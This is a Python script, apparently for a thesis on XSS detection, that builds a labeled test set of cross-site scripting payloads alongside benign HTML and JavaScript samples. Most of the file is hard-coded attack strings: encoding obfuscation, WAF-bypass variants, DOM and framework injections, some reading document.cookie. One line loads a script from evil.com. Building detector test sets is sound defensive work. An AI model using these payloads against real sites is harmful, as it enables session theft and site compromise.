#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
XSS变异攻击测试集生成器
=====================
根据开题报告要求，生成多种类型的变异攻击样本：
1. 编码混淆攻击（Base64, Hex, Unicode, URL编码等）
2. 标签变异攻击（非常规HTML标签）
3. 事件处理器变异
4. WAF绕过技术
5. 多层嵌套编码
6. DOM型XSS变异

数据来源参考：
- PortSwigger XSS Cheat Sheet (2025 Edition)
- PayloadsAllTheThings
- OWASP XSS Filter Evasion
"""

import json
import base64
import urllib.parse
import random
import os

class AdvancedXSSGenerator:
    """高级XSS变异样本生成器"""
    
    def __init__(self):
        # 基础攻击函数
        self.alert_functions = [
            'alert(1)', 'alert(document.domain)', 'alert(document.cookie)',
            'prompt(1)', 'confirm(1)', 'print()', 'console.log(1)'
        ]
        
        # HTML标签列表（包含非常规标签）
        self.html_tags = [
            'script', 'img', 'svg', 'body', 'iframe', 'input', 'button',
            'div', 'a', 'marquee', 'video', 'audio', 'object', 'embed',
            'form', 'textarea', 'select', 'details', 'math', 'table',
            'style', 'link', 'meta', 'base', 'template', 'slot',
            'animate', 'animatemotion', 'animatetransform', 'set',
            'xss', 'custom', 'x', 'isindex', 'image', 'keygen'
        ]
        
        # 事件处理器（包含罕见事件）
        self.event_handlers = [
            'onerror', 'onload', 'onclick', 'onmouseover', 'onfocus',
            'onblur', 'onchange', 'oninput', 'onkeyup', 'onkeydown',
            'onsubmit', 'onreset', 'ondblclick', 'oncontextmenu',
            'ondrag', 'ondragend', 'ondragenter', 'ondragleave',
            'ondragover', 'ondragstart', 'ondrop', 'onmousedown',
            'onmouseenter', 'onmouseleave', 'onmousemove', 'onmouseout',
            'onmouseup', 'onwheel', 'onscroll', 'oncopy', 'oncut',
            'onpaste', 'onanimationend', 'onanimationiteration',
            'onanimationstart', 'ontransitionend', 'ontoggle',
            'onpointerdown', 'onpointermove', 'onpointerup',
            'onbeforeinput', 'onbeforeprint', 'onafterprint',
            'onhashchange', 'onpopstate', 'onstorage', 'onoffline',
            'ononline', 'onmessage', 'onunhandledrejection',
            'onrejectionhandled', 'onsecuritypolicyviolation'
        ]
    
    # ==================== 1. 编码混淆攻击 ====================
    
    def generate_base64_payloads(self):
        """Base64编码变异"""
        payloads = []
        
        # 基础Base64编码
        scripts = [
            '<script>alert(1)</script>',
            '<script>alert(document.cookie)</script>',
            'javascript:alert(1)'
        ]
        
        for script in scripts:
            encoded = base64.b64encode(script.encode()).decode()
            payloads.extend([
                f'<object data="data:text/html;base64,{encoded}"></object>',
                f'<a href="data:text/html;base64,{encoded}">click</a>',
                f'<iframe src="data:text/html;base64,{encoded}"></iframe>',
                f'<embed src="data:text/html;base64,{encoded}">',
                f'<body onload="eval(atob(\'{encoded}\'))">',
                f'<img src=x onerror="eval(atob(\'{encoded}\'))">',
                f'<svg onload="eval(atob(\'{encoded}\'))">',
            ])
        
        return payloads
    
    def generate_hex_payloads(self):
        """十六进制编码变异"""
        payloads = []
        
        # JavaScript十六进制
        hex_alerts = [
            '\\x61\\x6c\\x65\\x72\\x74\\x28\\x31\\x29',  # alert(1)
            '\\x61\\x6c\\x65\\x72\\x74\\x28\\x64\\x6f\\x63\\x75\\x6d\\x65\\x6e\\x74\\x2e\\x63\\x6f\\x6f\\x6b\\x69\\x65\\x29',
        ]
        
        for hex_str in hex_alerts:
            payloads.extend([
                f'<img src=x onerror="eval(\'{hex_str}\')">',
                f'<svg onload="eval(\'{hex_str}\')">',
                f'<body onload="eval(\'{hex_str}\')">',
            ])
        
        # HTML实体十六进制
        payloads.extend([
            '<a href="&#x6A;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3A;alert(1)">click</a>',
            '<img src=x onerror="&#x61;&#x6C;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;">',
            '&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;',
        ])
        
        return payloads
    
    def generate_unicode_payloads(self):
        """Unicode编码变异"""
        payloads = []
        
        unicode_alerts = [
            '\\u0061\\u006c\\u0065\\u0072\\u0074\\u0028\\u0031\\u0029',  # alert(1)
            '\\u0061lert(1)',
            'al\\u0065rt(1)',
            'aler\\u0074(1)',
        ]
        
        for uni in unicode_alerts:
            payloads.extend([
                f'<img src=x onerror="eval(\'{uni}\')">',
                f'<svg onload="{uni}">',
                f'<body onload="{uni}">',
            ])
        
        # ES6 Unicode变体
        payloads.extend([
            '<img src=x onerror="\\u{61}lert(1)">',
            '<img src=x onerror="\\u{0061}\\u{006c}\\u{0065}\\u{0072}\\u{0074}(1)">',
        ])
        
        return payloads
    
    def generate_url_encoded_payloads(self):
        """URL编码变异"""
        payloads = []
        
        # 单层URL编码
        payloads.extend([
            '%3Cscript%3Ealert(1)%3C/script%3E',
            '%3Cimg%20src=x%20onerror=alert(1)%3E',
            '%3Csvg%20onload=alert(1)%3E',
        ])
        
        # 双层URL编码
        payloads.extend([
            '%253Cscript%253Ealert(1)%253C/script%253E',
            '%253Cimg%2520src=x%2520onerror=alert(1)%253E',
        ])
        
        # 混合编码
        payloads.extend([
            '<img src=x onerror=%61%6c%65%72%74(1)>',
            '<svg onload=%61lert(1)>',
        ])
        
        return payloads
    
    def generate_html_entity_payloads(self):
        """HTML实体编码变异"""
        payloads = []
        
        # 十进制HTML实体
        payloads.extend([
            '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;">click</a>',
            '&#60;script&#62;alert(1)&#60;/script&#62;',
            '<img src=x onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;">',
        ])
        
        # 带填充的HTML实体
        payloads.extend([
            '<a href="&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058alert(1)">click</a>',
            '<img src=x onerror="&#0000097lert(1)">',
        ])
        
        # 无分号HTML实体
        payloads.extend([
            '<a href="&#106avascript:alert(1)">click</a>',
            '<img src=x onerror="&#97lert(1)">',
        ])
        
        return payloads
    
    def generate_octal_payloads(self):
        """八进制编码变异"""
        payloads = []
        
        payloads.extend([
            '<img src=x onerror="eval(\'\\141\\154\\145\\162\\164\\50\\61\\51\')">',
            '<svg onload="eval(\'\\141lert(1)\')">',
        ])
        
        return payloads
    
    # ==================== 2. 标签变异攻击 ====================
    
    def generate_unusual_tag_payloads(self):
        """非常规标签变异"""
        payloads = []
        
        # 自定义标签
        payloads.extend([
            '<xss onmouseover="alert(1)">hover</xss>',
            '<x onclick="alert(1)">click</x>',
            '<custom onfocus="alert(1)" tabindex=1>focus</custom>',
        ])
        
        # SVG内部标签
        payloads.extend([
            '<svg><animate onbegin="alert(1)">',
            '<svg><animatetransform onbegin="alert(1)">',
            '<svg><set onbegin="alert(1)">',
            '<svg><discard onbegin="alert(1)">',
            '<svg><foreignObject><body onload="alert(1)">',
        ])
        
        # MathML标签
        payloads.extend([
            '<math><maction actiontype="statusline#http://google.com" xlink:href="javascript:alert(1)">click',
            '<math href="javascript:alert(1)">click</math>',
        ])
        
        # 已废弃但仍有效的标签
        payloads.extend([
            '<marquee onstart="alert(1)">',
            '<isindex action="javascript:alert(1)">',
            '<image src=x onerror="alert(1)">',
            '<bgsound src="javascript:alert(1)">',
        ])
        
        return payloads
    
    def generate_malformed_tag_payloads(self):
        """畸形标签变异"""
        payloads = []
        
        # 大小写混合
        payloads.extend([
            '<ScRiPt>alert(1)</sCrIpT>',
            '<IMG SRC=x OnErRoR=alert(1)>',
            '<sVg OnLoAd=alert(1)>',
        ])
        
        # 空格和换行变异
        payloads.extend([
            '<img\tsrc=x\tonerror=alert(1)>',
            '<img\nsrc=x\nonerror=alert(1)>',
            '<img\rsrc=x\ronerror=alert(1)>',
            '<img/src=x/onerror=alert(1)>',
            '<img  src = x  onerror = alert(1) >',
        ])
        
        # 未闭合标签
        payloads.extend([
            '<script>alert(1)',
            '<img src=x onerror=alert(1)',
            '<svg onload=alert(1)',
        ])
        
        # 多余字符
        payloads.extend([
            '<<script>alert(1)</script>',
            '<script<script>>alert(1)</script>',
            '</script><script>alert(1)</script>',
        ])
        
        return payloads
    
    # ==================== 3. 事件处理器变异 ====================
    
    def generate_rare_event_payloads(self):
        """罕见事件处理器"""
        payloads = []
        
        rare_events = [
            ('body', 'onpageshow', 'alert(1)'),
            ('body', 'onpagehide', 'alert(1)'),
            ('body', 'onhashchange', 'alert(1)'),
            ('body', 'onpopstate', 'alert(1)'),
            ('body', 'onbeforeunload', 'alert(1)'),
            ('input', 'onbeforeinput', 'alert(1)'),
            ('div', 'onpointerover', 'alert(1)'),
            ('div', 'onpointerdown', 'alert(1)'),
            ('div', 'onpointerenter', 'alert(1)'),
            ('div', 'onpointerleave', 'alert(1)'),
            ('div', 'onpointermove', 'alert(1)'),
            ('video', 'onloadstart', 'alert(1)'),
            ('video', 'onprogress', 'alert(1)'),
            ('video', 'onsuspend', 'alert(1)'),
            ('video', 'onemptied', 'alert(1)'),
            ('video', 'onstalled', 'alert(1)'),
            ('details', 'ontoggle', 'alert(1)'),
        ]
        
        for tag, event, func in rare_events:
            if tag == 'video':
                payloads.append(f'<{tag} {event}="{func}"><source src=x>')
            elif tag == 'details':
                payloads.append(f'<{tag} open {event}="{func}">x')
            else:
                payloads.append(f'<{tag} {event}="{func}">')
        
        # CSS动画事件
        payloads.extend([
            '<style>@keyframes x{}</style><xss style="animation-name:x" onanimationend="alert(1)"></xss>',
            '<style>@keyframes x{}</style><xss style="animation-name:x" onanimationstart="alert(1)"></xss>',
            '<style>:target{color:red;}</style><xss id=x style="transition:color 1s" ontransitionend=alert(1)></xss>',
        ])
        
        return payloads
    
    # ==================== 4. WAF绕过技术 ====================
    
    def generate_waf_bypass_payloads(self):
        """WAF绕过变异"""
        payloads = []
        
        # 注释绕过
        payloads.extend([
            '<script>/**/alert(1)/**/</script>',
            '<script>al/**/ert(1)</script>',
            '<img src=x onerror=/**/alert(1)/**/>',
            '<!--<script>-->alert(1)<!--</script>-->',
        ])
        
        # 字符串拼接绕过
        payloads.extend([
            '<script>eval("al"+"ert(1)")</script>',
            '<script>window["al"+"ert"](1)</script>',
            '<script>this["al"+"ert"](1)</script>',
            '<img src=x onerror="window[\'alert\'](1)">',
            '<img src=x onerror="self[\'alert\'](1)">',
            '<img src=x onerror="top[\'alert\'](1)">',
        ])
        
        # 函数构造器绕过
        payloads.extend([
            '<script>Function("alert(1)")()</script>',
            '<script>new Function("alert(1)")()</script>',
            '<script>[].constructor.constructor("alert(1)")()</script>',
            '<img src=x onerror="Function`alert(1)`()">',
        ])
        
        # setTimeout/setInterval绕过
        payloads.extend([
            '<script>setTimeout("alert(1)",0)</script>',
            '<script>setInterval("alert(1)",0)</script>',
            '<img src=x onerror="setTimeout(alert,0,1)">',
        ])
        
        # eval变体绕过
        payloads.extend([
            '<script>eval.call(null,"alert(1)")</script>',
            '<script>eval.apply(null,["alert(1)"])</script>',
            '<script>(0,eval)("alert(1)")</script>',
        ])
        
        # 模板字符串绕过
        payloads.extend([
            '<script>alert`1`</script>',
            '<img src=x onerror="alert`1`">',
            '<script>`${alert(1)}`</script>',
        ])
        
        # throw异常绕过
        payloads.extend([
            '<script>onerror=alert;throw 1</script>',
            '<img src=x onerror="onerror=alert;throw 1">',
        ])
        
        # 数组方法绕过
        payloads.extend([
            '<script>[1].find(alert)</script>',
            '<script>[1].map(alert)</script>',
            '<script>[1].filter(alert)</script>',
            '<script>[1].forEach(alert)</script>',
            '<script>[1].reduce(alert,1)</script>',
        ])
        
        # 括号绕过
        payloads.extend([
            '<img src=x onerror=alert`1`>',
            '<img src=x onerror="location=name" id="javascript:alert(1)">',
        ])
        
        return payloads
    
    def generate_protocol_bypass_payloads(self):
        """协议绕过变异"""
        payloads = []
        
        # javascript协议变体
        payloads.extend([
            '<a href="javascript:alert(1)">click</a>',
            '<a href="javascript://%0Aalert(1)">click</a>',
            '<a href="javascript://%0Dalert(1)">click</a>',
            '<a href="  javascript:alert(1)">click</a>',
            '<a href="jAvAsCrIpT:alert(1)">click</a>',
            '<a href="java\tscript:alert(1)">click</a>',
            '<a href="java\nscript:alert(1)">click</a>',
            '<a href="java\rscript:alert(1)">click</a>',
            '<a href="\x00javascript:alert(1)">click</a>',
        ])
        
        # data协议变体
        payloads.extend([
            '<a href="data:text/html,<script>alert(1)</script>">click</a>',
            '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">click</a>',
            '<object data="data:text/html,<script>alert(1)</script>">',
        ])
        
        # vbscript协议（IE特定）
        payloads.extend([
            '<a href="vbscript:msgbox(1)">click</a>',
        ])
        
        return payloads
    
    # ==================== 5. 多层嵌套编码 ====================
    
    def generate_nested_encoding_payloads(self):
        """多层嵌套编码变异"""
        payloads = []
        
        # HTML + Unicode
        payloads.extend([
            '<a href="javascript:&bsol;u0061lert(1)">click</a>',
            '<a href="javascript:&#92;u0061lert(1)">click</a>',
        ])
        
        # URL + HTML
        payloads.extend([
            '<a href="javascript:%26%2397%3Blert(1)">click</a>',
        ])
        
        # Base64 + Hex
        payloads.extend([
            '<img src=x onerror="eval(atob(\'\\x59\\x57\\x78\\x6c\\x63\\x6e\\x51\\x6f\\x4d\\x53\\x6b\\x3d\'))">',
        ])
        
        # 三层编码
        payloads.extend([
            '%253C%253Fxml%2520version%253D%25221.0%2522%253F%253E',
        ])
        
        return payloads
    
    # ==================== 6. DOM型XSS变异 ====================
    
    def generate_dom_xss_payloads(self):
        """DOM型XSS变异"""
        payloads = []
        
        # location相关
        payloads.extend([
            '<script>location="javascript:alert(1)"</script>',
            '<script>location.href="javascript:alert(1)"</script>',
            '<script>location.assign("javascript:alert(1)")</script>',
            '<script>location.replace("javascript:alert(1)")</script>',
            '<img src=x onerror="location=`javascript:alert\\x281\\x29`">',
        ])
        
        # document.write相关
        payloads.extend([
            '<script>document.write("<script>alert(1)<\\/script>")</script>',
            '<script>document.writeln("<img src=x onerror=alert(1)>")</script>',
        ])
        
        # innerHTML相关
        payloads.extend([
            '<script>document.body.innerHTML="<img src=x onerror=alert(1)>"</script>',
            '<script>document.getElementById("x").innerHTML="<svg onload=alert(1)>"</script>',
        ])
        
        # jQuery相关
        payloads.extend([
            '<script>$("body").html("<img src=x onerror=alert(1)>")</script>',
            '<script>$("body").append("<svg onload=alert(1)>")</script>',
        ])
        
        # postMessage相关
        payloads.extend([
            '<script>window.postMessage("<img src=x onerror=alert(1)>","*")</script>',
        ])
        
        return payloads
    
    # ==================== 7. 特殊字符绕过 ====================
    
    def generate_special_char_payloads(self):
        """特殊字符绕过变异"""
        payloads = []
        
        # 空字节绕过
        payloads.extend([
            '<scr\x00ipt>alert(1)</script>',
            '<img src=x one\x00rror=alert(1)>',
        ])
        
        # BOM绕过
        payloads.extend([
            '\ufeff<script>alert(1)</script>',
        ])
        
        # 零宽字符
        payloads.extend([
            '<scr\u200bipt>alert(1)</script>',
            '<img src=x on\u200berror=alert(1)>',
        ])
        
        # 全角字符
        payloads.extend([
            '＜script＞alert(1)＜/script＞',
        ])
        
        return payloads
    
    # ==================== 8. 框架特定变异 ====================
    
    def generate_framework_payloads(self):
        """前端框架特定变异"""
        payloads = []
        
        # AngularJS
        payloads.extend([
            '{{constructor.constructor("alert(1)")()}}',
            '{{$on.constructor("alert(1)")()}}',
            '{{$eval.constructor("alert(1)")()}}',
            '<input ng-focus="$event.view.alert(1)">',
        ])
        
        # Vue.js
        payloads.extend([
            '<x v-if="_c.constructor(\'alert(1)\')()">',
            '<x v-show="_c.constructor(\'alert(1)\')()">',
        ])
        
        # React (dangerouslySetInnerHTML绕过)
        payloads.extend([
            '{"__html":"<img src=x onerror=alert(1)>"}',
        ])
        
        return payloads
    
    # ==================== 生成正常样本 ====================
    
    def generate_benign_samples(self):
        """生成正常样本（用于平衡测试集）"""
        benign = []
        
        # 正常HTML内容
        benign.extend([
            '<div class="container">Hello World</div>',
            '<p>This is a paragraph with <strong>bold</strong> text.</p>',
            '<a href="https://example.com">Click here</a>',
            '<img src="image.jpg" alt="description">',
            '<ul><li>Item 1</li><li>Item 2</li></ul>',
            '<form action="/submit" method="post"><input type="text" name="username"></form>',
            '<table><tr><td>Data</td></tr></table>',
            '<h1>Page Title</h1>',
            '<span style="color: red;">Colored text</span>',
            '<video src="video.mp4" controls></video>',
        ])
        
        # 正常JavaScript片段
        benign.extend([
            'function add(a, b) { return a + b; }',
            'const arr = [1, 2, 3].map(x => x * 2);',
            'document.getElementById("btn").addEventListener("click", handler);',
            'fetch("/api/data").then(res => res.json());',
            'console.log("Debug message");',
            'localStorage.setItem("key", "value");',
            'window.location.href = "/dashboard";',
            'const obj = { name: "John", age: 30 };',
        ])
        
        # 包含alert等关键词但非攻击
        benign.extend([
            '<div class="alert alert-success">Operation successful!</div>',
            '<button class="btn-confirm">Confirm</button>',
            '<span class="prompt-text">Please enter your name</span>',
            'The script ran successfully without errors.',
            'Use onerror callback for error handling.',
            'The onclick handler is deprecated.',
            'document.cookie usage for analytics.',
        ])
        
        # 看起来像攻击但实际是正常的
        benign.extend([
            '&lt;script&gt;alert(1)&lt;/script&gt;',  # 已转义
            '`<script>${variable}</script>`',  # 模板字符串
            "const html = '<img src=x>';",  # 字符串中的HTML
            'regex = /<script>.*?<\\/script>/gi;',  # 正则表达式
            '// <script>alert(1)</script>',  # 注释
            '/* onerror=alert(1) */',  # 块注释
        ])
        
        return benign
    
    # ==================== 主生成函数 ====================
    
    def generate_all_payloads(self):
        """生成所有类型的攻击载荷"""
        all_payloads = {
            'base64_encoding': self.generate_base64_payloads(),
            'hex_encoding': self.generate_hex_payloads(),
            'unicode_encoding': self.generate_unicode_payloads(),
            'url_encoding': self.generate_url_encoded_payloads(),
            'html_entity': self.generate_html_entity_payloads(),
            'octal_encoding': self.generate_octal_payloads(),
            'unusual_tags': self.generate_unusual_tag_payloads(),
            'malformed_tags': self.generate_malformed_tag_payloads(),
            'rare_events': self.generate_rare_event_payloads(),
            'waf_bypass': self.generate_waf_bypass_payloads(),
            'protocol_bypass': self.generate_protocol_bypass_payloads(),
            'nested_encoding': self.generate_nested_encoding_payloads(),
            'dom_xss': self.generate_dom_xss_payloads(),
            'special_chars': self.generate_special_char_payloads(),
            'framework_specific': self.generate_framework_payloads(),
        }
        
        return all_payloads
    
    def create_test_dataset(self, output_dir='data'):
        """创建完整测试数据集"""
        os.makedirs(output_dir, exist_ok=True)
        
        # 生成所有攻击样本
        attack_payloads = self.generate_all_payloads()
        benign_samples = self.generate_benign_samples()
        
        # 统计信息
        stats = {'categories': {}, 'total_attacks': 0, 'total_benign': 0}
        
        # 准备数据
        test_data = []
        
        # 添加攻击样本
        for category, payloads in attack_payloads.items():
            stats['categories'][category] = len(payloads)
            stats['total_attacks'] += len(payloads)
            for payload in payloads:
                test_data.append({
                    'payload': payload,
                    'label': 1,
                    'category': category,
                    'type': 'attack'
                })
        
        # 添加正常样本
        stats['total_benign'] = len(benign_samples)
        for sample in benign_samples:
            test_data.append({
                'payload': sample,
                'label': 0,
                'category': 'benign',
                'type': 'normal'
            })
        
        # 保存数据集
        dataset_path = os.path.join(output_dir, 'advanced_xss_testset.json')
        with open(dataset_path, 'w', encoding='utf-8') as f:
            json.dump({
                'metadata': {
                    'description': 'XSS变异攻击测试集 - 用于验证模型泛化能力',
                    'total_samples': len(test_data),
                    'attack_samples': stats['total_attacks'],
                    'benign_samples': stats['total_benign'],
                    'categories': stats['categories']
                },
                'data': test_data
            }, f, ensure_ascii=False, indent=2)
        
        # 同时生成CSV格式
        csv_path = os.path.join(output_dir, 'advanced_xss_testset.csv')
        with open(csv_path, 'w', encoding='utf-8') as f:
            f.write('payload,label,category\n')
            for item in test_data:
                # 转义CSV特殊字符
                payload = item['payload'].replace('"', '""')
                f.write(f'"{payload}",{item["label"]},{item["category"]}\n')
        
        # 打印统计
        print("=" * 60)
        print("📊 XSS变异攻击测试集生成完成")
        print("=" * 60)
        print(f"📁 保存位置: {dataset_path}")
        print(f"📁 CSV格式: {csv_path}")
        print(f"\n📈 数据统计:")
        print(f"   总样本数: {len(test_data)}")
        print(f"   攻击样本: {stats['total_attacks']}")
        print(f"   正常样本: {stats['total_benign']}")
        print(f"\n📂 攻击类别分布:")
        for cat, count in sorted(stats['categories'].items(), key=lambda x: -x[1]):
            print(f"   {cat}: {count}")
        print("=" * 60)
        
        return dataset_path, stats


# 外部payload补充列表（从GitHub等来源）
EXTERNAL_PAYLOADS_LIST = [
    # PortSwigger XSS Cheat Sheet 精选 (2025)
    '<style>@keyframes x{}</style><xss style="animation-name:x" onanimationend="alert(1)"></xss>',
    '<style>:target{color:red;}</style><xss id=x style="transition:color 1s" ontransitionend=alert(1)></xss>',
    '<svg><discard onbegin=alert(1)>',
    '<input onbeforeinput=alert(1)>',
    '<img src=x onerror=location=atob`amF2YXNjcmlwdDphbGVydCgxKQ==`>',
    # PayloadsAllTheThings精选
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
    '<script>Object.defineProperties(window, {xss: {value: {x: function() {return alert(1)}}}});xss.x()</script>',
    # OWASP精选
    '<META HTTP-EQUIV="refresh" CONTENT="0;url=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">',
    '<SCRIPT/XSS SRC="http://evil.com/xss.js"></SCRIPT>',
    # 现代浏览器特定
    '<svg><animate onbegin="alert(1)" attributeName=x dur=1s>',
    '<math><maction actiontype="toggle"><mi>click me</mi></maction></math>',
]


if __name__ == '__main__':
    generator = AdvancedXSSGenerator()
    dataset_path, stats = generator.create_test_dataset()
